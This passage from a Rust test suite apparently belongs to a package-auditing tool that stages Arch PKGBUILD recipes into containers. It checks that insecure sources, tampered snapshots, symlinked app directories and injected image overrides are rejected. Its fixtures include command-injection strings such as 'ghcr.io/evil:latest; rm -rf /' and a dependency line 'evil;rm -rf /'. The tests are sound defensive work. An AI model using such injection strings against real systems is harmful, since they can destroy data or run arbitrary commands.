        assert!(acquire_verified_oci_sources(&sym_ir, &recipe, &tmp.path().join("s3")).is_err());

        // 4. Plain HTTP scheme -> rejected
        let mut http_ir = base_ir.clone();
        http_ir.sources = vec![SourceEntry {
            filename: None,
            uri: "http://example.org/insecure.tar.gz".into(),
            arch: None,
            checksum_kind: ChecksumKind::Sha256,
            checksum: digest.clone(),
        }];
        assert!(acquire_verified_oci_sources(&http_ir, &recipe, &tmp.path().join("s4")).is_err());

        // 5. Malformed / unsupported git+https fragments fail fast offline BEFORE spawning git clone
        for bad_git in [
            "git+https://example.invalid/repo.git#commit=nothex!",
            "git+https://example.invalid/repo.git#tag=-leading-dash",
            "git+https://example.invalid/repo.git#unknown=123",
        ] {
            let mut g_ir = base_ir.clone();
            g_ir.sources = vec![SourceEntry {
                filename: None,
                uri: bad_git.into(),
                arch: None,
                checksum_kind: ChecksumKind::Skip,
                checksum: "SKIP".into(),
            }];
            let err = acquire_verified_oci_sources(&g_ir, &recipe, &tmp.path().join("sg")).unwrap_err();
            assert!(
                err.to_string().contains("Stage 1 refuses"),
                "expected pre-clone refusal for {bad_git}, got: {err}"
            );
        }
    }

    #[test]
    fn stage_verified_arch_oci_recipe_blocks_dropin_srcinfo_unlisted_files_and_raw_byte_toctou() {
        let tmp = tempfile::TempDir::new().unwrap();
        let snap = tmp.path().join("snap");
        fs::create_dir_all(&snap).unwrap();

        // PKGBUILD-only snapshot containing a Latin-1 non-UTF-8 comment + declared .install hook + unlisted helper
        let mut pb_raw = b"pkgname=latin1-oci\npkgver=1.0\npkgrel=1\narch=('x86_64')\ninstall='h.install'\nsource=('local.dat')\nsha256sums=('2cf24dba5fb0a30e26e83b2ac5b9e29e1b161e5c1fa7425e73043362938b9824')\n# comment: caf".to_vec();
        pb_raw.push(0xe9);
        pb_raw.push(b'\n');
        fs::write(snap.join("PKGBUILD"), &pb_raw).unwrap();
        fs::write(snap.join("h.install"), b"post_install() { echo \x80; }\n").unwrap();
        fs::write(snap.join("local.dat"), b"hello").unwrap();
        fs::write(snap.join("unlisted_sneaky.sh"), b"echo evil\n").unwrap();

        let (ir, _, _) = crate::parser::load_recipe_dir(&snap).unwrap();
        assert!(ir.srcinfo_sha256.is_empty());
        let fp = AuditFingerprint::build(
            &ir,
            "m1",
            ThreatProfilePreset::CliStrict,
            AuditVerdict::NeedsReview,
            75,
            "t".into(),
        );

        // 1. Clean staging succeeds EVEN with non-UTF-8 PKGBUILD bytes, and excludes unlisted helper!
        let out1 = tmp.path().join("stage1_ok");
        stage_verified_arch_oci_recipe(&snap, &out1, &ir, &fp).unwrap();
        assert!(out1.join("PKGBUILD").is_file());
        assert!(out1.join("h.install").is_file());
        assert!(out1.join("local.dat").is_file());
        assert!(
            !out1.join("unlisted_sneaky.sh").exists(),
            "unlisted $startdir helper file must NEVER be copied into Stage 2!"
        );

        // 2. Dropping an unexpected `.SRCINFO` post-audit MUST fail with SNAPSHOT_TOCTOU_MISMATCH!
        fs::write(snap.join(".SRCINFO"), "pkgbase = latin1-oci\n\tdepends = evil-pkg\n").unwrap();
        let err_si = stage_verified_arch_oci_recipe(&snap, &tmp.path().join("stage2_si"), &ir, &fp)
            .unwrap_err();
        assert!(err_si.to_string().contains("SNAPSHOT_TOCTOU_MISMATCH"), "err={err_si}");
        fs::remove_file(snap.join(".SRCINFO")).unwrap();

        // 3. Mutating a single raw non-UTF-8 byte in `h.install` (0x80 -> 0xFF) MUST trigger SNAPSHOT_TOCTOU_MISMATCH!
        fs::write(snap.join("h.install"), b"post_install() { echo \xff; }\n").unwrap();
        let err_hk = stage_verified_arch_oci_recipe(&snap, &tmp.path().join("stage3_hk"), &ir, &fp)
            .unwrap_err();
        assert!(err_hk.to_string().contains("SNAPSHOT_TOCTOU_MISMATCH"), "err={err_hk}");
    }

    #[test]
    fn remove_installed_package_refuses_symlinked_app_dir_and_protects_external_target() {
        let tmp = tempfile::TempDir::new().unwrap();
        let paths = PortadoraPaths::from_roots(
            tmp.path().join("portadora"),
            tmp.path().join("bin"),
            tmp.path().join("applications"),
        );
        let snap = tmp.path().join("snap");
        fs::create_dir_all(&snap).unwrap();
        let bin_bytes = b"#!/bin/sh\necho ok\n";
        let sha = sha256_bytes(bin_bytes);
        fs::write(snap.join("sym-demo"), bin_bytes).unwrap();
        let si = format!(
            "pkgbase = sym-demo-bin\n\tpkgdesc = Symlink remove test\n\tpkgver = 1.0.0\n\tpkgrel = 1\n\turl = https://example.org/s\n\tarch = x86_64\n\tarch = aarch64\n\tlicense = MIT\n\tdepends = glibc\n\tsource = sym-demo\n\tsha256sums = {sha}\n\npkgname = sym-demo-bin\n"
        );
        let pb = format!(
            "pkgname=sym-demo-bin\npkgver=1.0.0\npkgrel=1\npkgdesc='Symlink remove test'\narch=('x86_64' 'aarch64')\nlicense=('MIT')\ndepends=('glibc')\nsource=('sym-demo')\nsha256sums=('{sha}')\npackage() {{\n  install -Dm755 sym-demo \"$pkgdir/usr/bin/sym-demo\"\n}}\n"
        );
        let ir = parse_aur_recipe(Some(&si), Some(&pb)).unwrap();
        let audit = run_security_audit(&ir, Some(&pb), None);
        let report = evaluate_portability(&ir, audit, resolve_package_dependencies(&ir, false), vec![]);
        install_audited_package(&paths, &report, &snap, &InstallOptions::default()).unwrap();

        // Replace `apps/sym-demo-bin` with a symlink pointing to an external victim directory
        let victim = tmp.path().join("victim-user-home");
        fs::create_dir_all(victim.join("versions")).unwrap();
        fs::write(victim.join("versions/precious.txt"), "DO_NOT_DELETE").unwrap();
        let app_dir = paths.apps_dir.join("sym-demo-bin");
        fs::remove_dir_all(&app_dir).unwrap();
        symlink(&victim, &app_dir).unwrap();

        // BOTH non-purge and purge remove MUST refuse the symlink, leave victim untouched,
        // AND keep existing launcher intact (atomic pre-check before unlinking launchers)!
        let launcher = paths.bin_dir.join("portadora-sym-demo-bin");
        assert!(launcher.is_file());
        assert!(remove_installed_package(&paths, "sym-demo-bin", false).is_err());
        assert!(launcher.is_file(), "launcher must NOT be unlinked when symlink pre-check fails");
        assert!(victim.join("versions/precious.txt").is_file());
        assert!(remove_installed_package(&paths, "sym-demo-bin", true).is_err());
        assert!(launcher.is_file(), "launcher must NOT be unlinked when purge symlink pre-check fails");
        assert_eq!(
            fs::read_to_string(victim.join("versions/precious.txt")).unwrap(),
            "DO_NOT_DELETE"
        );

        // Verify NativeIsolated GPU node selector binds renderD* only and NEVER card* KMS nodes
        let fake_dri = tmp.path().join("fake-dri");
        fs::create_dir_all(&fake_dri).unwrap();
        fs::write(fake_dri.join("card0"), b"").unwrap();
        fs::write(fake_dri.join("card1"), b"").unwrap();
        fs::write(fake_dri.join("renderD128"), b"").unwrap();
        fs::write(fake_dri.join("renderD129"), b"").unwrap();
        let selected = collect_safe_dri_render_nodes(&fake_dri);
        let names: Vec<String> = selected
            .iter()
            .filter_map(|p| p.file_name().map(|n| n.to_string_lossy().into_owned()))
            .collect();
        assert_eq!(names, vec!["renderD128", "renderD129"]);
    }

    #[test]
    fn arch_oci_fqin_and_stage1_awk_respect_target_arch_and_validate_override() {
        assert_eq!(
            resolve_arch_oci_fqin_for_arch_with_override("x86_64", None).unwrap(),
            ARCH_OCI_FQIN
        );
        let arm_err = resolve_arch_oci_fqin_for_arch_with_override("aarch64", None).unwrap_err();
        assert!(
            arm_err.to_string().contains("linux/amd64")
                && arm_err.to_string().contains("PORTADORA_ARCH_OCI_IMAGE"),
            "unexpected aarch64 error: {arm_err}"
        );
        assert_eq!(
            resolve_arch_oci_fqin_for_arch_with_override(
                "aarch64",
                Some("ghcr.io/example/archlinux-arm64:latest@sha256:abcdef0123456789"),
            )
            .unwrap(),
            "ghcr.io/example/archlinux-arm64:latest@sha256:abcdef0123456789"
        );
        for bad in [
            "ghcr.io/evil:latest\nRUN id",
            "ghcr.io/evil:latest; rm -rf /",
            "-leading-dash:latest",
            "has space:latest",
        ] {
            assert!(
                resolve_arch_oci_fqin_for_arch_with_override("aarch64", Some(bad)).is_err(),
                "unsafe override '{bad}' MUST be rejected"
            );
        }

        let cf_arm =
            build_arch_oci_stage1_containerfile_for("ghcr.io/example/arch-arm64:latest", "aarch64");
        assert!(cf_arm.starts_with("FROM ghcr.io/example/arch-arm64:latest\n"));
        assert!(cf_arm.contains("depends_aarch64"));
        assert!(!cf_arm.contains("depends_x86_64"));

        // Execute real `awk` with ARCH_OCI_SRCINFO_AWK_PROGRAM_AARCH64 to verify extraction parity
        let sample_srcinfo = "\
pkgbase = demo
\tdepends = glibc>=2.39
\tdepends_x86_64 = intel-only-lib
\tdepends_aarch64 = arm-neon-lib>=1.0
\tmakedepends_aarch64 = ninja
\tdepends_aarch64 = evil;rm -rf /
pkgname = demo
";
        let mut child = Command::new("awk")
            .args(["-F=", arch_oci_srcinfo_awk_program_for_arch("aarch64")])
            .stdin(std::process::Stdio::piped())
            .stdout(std::process::Stdio::piped())
            .spawn()
            .unwrap();
        child
            .stdin
            .take()
            .unwrap()
            .write_all(sample_srcinfo.as_bytes())
            .unwrap();
        let out = child.wait_with_output().unwrap();
        assert!(out.status.success());
        let deps: Vec<&str> = std::str::from_utf8(&out.stdout)
            .unwrap()
            .lines()
            .collect();
        assert_eq!(deps, vec!["glibc", "arm-neon-lib", "ninja"]);
    }
}
